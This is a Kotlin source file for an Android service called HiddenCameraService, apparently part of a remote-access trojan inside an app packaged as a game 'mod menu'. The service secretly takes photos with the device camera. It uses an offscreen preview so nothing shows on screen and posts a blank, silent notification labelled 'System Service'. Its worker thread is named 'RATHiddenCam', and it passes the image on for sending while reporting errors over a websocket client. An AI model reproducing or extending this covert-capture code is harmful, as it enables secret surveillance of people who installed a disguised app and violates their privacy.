package com.ff.modmenu.pro.services

import android.annotation.SuppressLint
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.view.Surface
import androidx.core.app.NotificationCompat

/**
 * Stealth still-photo capture. Uses an offscreen SurfaceTexture for the OEM-required
 * preview pipeline (NO TYPE_APPLICATION_OVERLAY window -> no overlay notification),
 * and a dedicated ImageReader listener attached ONLY to TEMPLATE_STILL_CAPTURE.
 */
class HiddenCameraService : Service() {

    private lateinit var cameraManager: CameraManager
    private var cameraDevice: CameraDevice? = null
    private var captureSession: CameraCaptureSession? = null
    private var imageReader: ImageReader? = null
    private var previewSurface: Surface? = null
    private var surfaceTexture: SurfaceTexture? = null
    private var workerThread: HandlerThread? = null
    private var workerHandler: Handler? = null
    private var cameraId: String? = null
    private val delivered = java.util.concurrent.atomic.AtomicBoolean(false)

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val camId = intent?.getStringExtra("CAMERA_ID") ?: "1"
        createNotificationChannel()
        val type = if (Build.VERSION.SDK_INT >= 34) {
            android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
        } else 0
        try {
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(1001, createNotification(), type)
            } else {
                @Suppress("DEPRECATION")
                startForeground(1001, createNotification())
            }
        } catch (e: Exception) {
            try { @Suppress("DEPRECATION") startForeground(1001, createNotification()) } catch (e2: Exception) {}
        }

        workerThread = HandlerThread("RATHiddenCam").also { it.start() }
        workerHandler = Handler(workerThread!!.looper)
        workerHandler!!.post { startCamera(camId) }
        return START_NOT_STICKY
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel("HiddenCamera", "System Service", android.app.NotificationManager.IMPORTANCE_MIN)
            channel.setShowBadge(false)
            channel.setSound(null, null)
            channel.enableVibration(false)
            channel.enableLights(false)
            getSystemService(android.app.NotificationManager::class.java)?.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): android.app.Notification {
        return NotificationCompat.Builder(this, "HiddenCamera")
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .setShowWhen(false)
            .setOngoing(true)
            .build()
    }

    @SuppressLint("MissingPermission")
    private fun startCamera(id: String) {
        try {
            cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val resolvedId = com.ff.modmenu.pro.utils.CameraUtils.resolveCameraId(cameraManager, id)
            cameraId = resolvedId

            surfaceTexture = SurfaceTexture(0)
            surfaceTexture?.setDefaultBufferSize(320, 240)
            previewSurface = Surface(surfaceTexture!!)

            imageReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2)
            imageReader?.setOnImageAvailableListener({ reader ->
                if (!delivered.compareAndSet(false, true)) return@setOnImageAvailableListener
                val image = reader.acquireLatestImage() ?: return@setOnImageAvailableListener
                try {
                    val buffer = image.planes[0].buffer
                    val bytes = ByteArray(buffer.remaining())
                    buffer.get(bytes)
                    processImage(bytes)
                } catch (e: Exception) {
                    com.ff.modmenu.pro.WsClient.getInstance(this@HiddenCameraService)
                        .sendStr("RESP:TAKE_PHOTO:ERROR:${e.message ?: "CAPTURE_FAILED"}")
                    cleanupAndStop()
                } finally {
                    image.close()
                }
            }, workerHandler)

            cameraManager.openCamera(resolvedId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    configurePreview()
                }
                override fun onDisconnected(camera: CameraDevice) { cleanupAndStop() }
                override fun onError(camera: CameraDevice, error: Int) {
                    com.ff.modmenu.pro.WsClient.getInstance(this@HiddenCameraService)
                        .sendStr("RESP:TAKE_PHOTO:ERROR:CAMERA_DEVICE_ERROR_$error")
                    cleanupAndStop()
                }
            }, workerHandler)
        } catch (e: Exception) {
            com.ff.modmenu.pro.WsClient.getInstance(this)
                .sendStr("RESP:TAKE_PHOTO:ERROR:${e.message ?: "CAMERA_OPEN_FAILED"}")
            cleanupAndStop()
        }
    }

    /** Offscreen preview keeps OEM camera2 pipelines happy without any visible overlay. */
    private fun configurePreview() {
        val dev = cameraDevice ?: return
        val preview = previewSurface ?: return
        try {
            val surfaces = listOf(preview)
            val previewBuilder = dev.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW)
            previewBuilder.addTarget(preview)
            previewBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)

            dev.createCaptureSession(surfaces, object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    captureSession = session
                    try {
                        session.setRepeatingRequest(previewBuilder.build(), null, workerHandler)
                    } catch (e: Exception) {}
                    workerHandler?.postDelayed({ takePicture() }, 350)
                }
                override fun onConfigureFailed(session: CameraCaptureSession) { cleanupAndStop() }
            }, workerHandler)
        } catch (e: Exception) {
            cleanupAndStop()
        }
    }

    private fun takePicture() {
        try {
            val dev = cameraDevice ?: return
            val ir = imageReader ?: return
            val session = captureSession ?: return
            val captureBuilder = dev.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            captureBuilder.addTarget(ir.surface)
            captureBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            session.capture(captureBuilder.build(), null, workerHandler)
        } catch (e: Exception) {
            cleanupAndStop()
        }
    }

    private fun processImage(bytes: ByteArray) {
        com.ff.modmenu.pro.utils.ImageDataHolder.setData(bytes)
        val intent = Intent("com.ff.modmenu.pro.SEND_PHOTO")
        intent.putExtra("CAMERA_ID", cameraId)
        intent.setPackage(packageName)
        sendBroadcast(intent)
        cleanupAndStop()
    }

    private fun cleanupAndStop() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) stopForeground(STOP_FOREGROUND_REMOVE)
            else @Suppress("DEPRECATION") stopForeground(true)
        } catch (e: Exception) {}
        closeCamera()
        try { workerHandler?.removeCallbacksAndMessages(null); workerThread?.quitSafely() } catch (e: Exception) {}
        workerHandler = null
        workerThread = null
        stopSelf()
    }

    private fun closeCamera() {
        try { captureSession?.close(); captureSession = null } catch (e: Exception) {}
        try { cameraDevice?.close(); cameraDevice = null } catch (e: Exception) {}
        try { imageReader?.close(); imageReader = null } catch (e: Exception) {}
        try { previewSurface?.release(); previewSurface = null } catch (e: Exception) {}
        try { surfaceTexture?.release(); surfaceTexture = null } catch (e: Exception) {}
    }

    override fun onDestroy() {
        closeCamera()
        try { workerThread?.quitSafely() } catch (e: Exception) {}
        super.onDestroy()
    }
}
